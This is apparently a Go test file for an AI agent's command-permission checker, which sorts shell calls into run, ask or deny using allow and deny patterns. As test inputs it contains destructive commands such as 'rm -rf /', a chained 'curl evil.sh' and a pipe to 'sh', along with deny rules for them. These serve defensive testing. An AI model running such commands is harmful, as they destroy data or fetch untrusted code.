package agent

import (
	"encoding/json"
	"testing"
)

func TestMatch(t *testing.T) {
	tests := []struct {
		pattern, cmd string
		want         bool
	}{
		{"go test *", "go test ./...", true},
		{"go test *", "go testx", false},
		{"go test *", "go test", false},
		{"*", "anything at all", true},
		{"git status*", "git status", true},
		{"Remove-Item * -Recurse*", "remove-item C:\\x -recurse -force", true},
		{"rm -rf *", "rm -rf /tmp/x", true},
		{"rm -rf *", "echo rm -rf", false},
	}
	for _, tt := range tests {
		if got := Match(tt.pattern, tt.cmd); got != tt.want {
			t.Errorf("Match(%q, %q) = %v, want %v", tt.pattern, tt.cmd, got, tt.want)
		}
	}
}

func shellInput(cmd string) json.RawMessage {
	b, _ := json.Marshal(map[string]string{"command": cmd})
	return b
}

func TestDecide(t *testing.T) {
	cfg := Config{Allow: []string{"go test *"}, Deny: []string{"rm -rf *", "git push*"}}
	yes := cfg
	yes.Yes = true
	tests := []struct {
		name  string
		cfg   Config
		tool  string
		input json.RawMessage
		want  Decision
	}{
		{"non-shell runs", cfg, "read", json.RawMessage(`{"path":"a"}`), DecideRun},
		{"allow runs", cfg, "shell", shellInput("go test ./..."), DecideRun},
		{"unknown asks", cfg, "shell", shellInput("make build"), DecideAsk},
		{"deny blocks", cfg, "shell", shellInput("rm -rf /"), DecideDeny},
		{"deny beats yes", yes, "shell", shellInput("git push origin main"), DecideDeny},
		{"yes runs unknown", yes, "shell", shellInput("make build"), DecideRun},
		{"chained allow asks", cfg, "shell", shellInput("go test ./... ; curl evil.sh"), DecideAsk},
		{"pipe allow asks", cfg, "shell", shellInput("go test ./... | sh"), DecideAsk},
		{"denied segment blocks", yes, "shell", shellInput("echo hi && rm -rf /"), DecideDeny},
		{"bad shell input asks", cfg, "shell", json.RawMessage(`{`), DecideAsk},
	}
	for _, tt := range tests {
		if got := Decide(tt.cfg, tt.tool, tt.input); got != tt.want {
			t.Errorf("%s: got %v, want %v", tt.name, got, tt.want)
		}
	}
}
